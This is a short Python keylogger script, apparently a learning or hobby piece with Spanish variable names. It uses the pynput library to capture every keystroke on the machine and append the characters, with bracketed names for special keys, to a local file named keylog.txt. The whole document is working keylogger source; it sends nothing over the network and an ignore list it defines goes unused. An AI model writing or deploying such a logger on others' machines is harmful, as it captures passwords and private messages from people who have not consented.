from pynput import keyboard

IGNORAR = [
    "Key.shift",
    "Key.shift_r",
    "Key.ctrl_l",
    "Key.ctrl_r",
    "Key.alt_l",
    "Key.alt_r",
    "Key.cmd",
    "Key.cmd_r",
    "Key.tab",
    "Key.caps_lock",
    "Key.esc",
    "Key.enter",
    "Key.backspace"
]

def on_press(key):
    try:
        with open("keylog.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        with open("keylog.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write("[ESC]")
            else:
                f.write(f"[{key}]")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()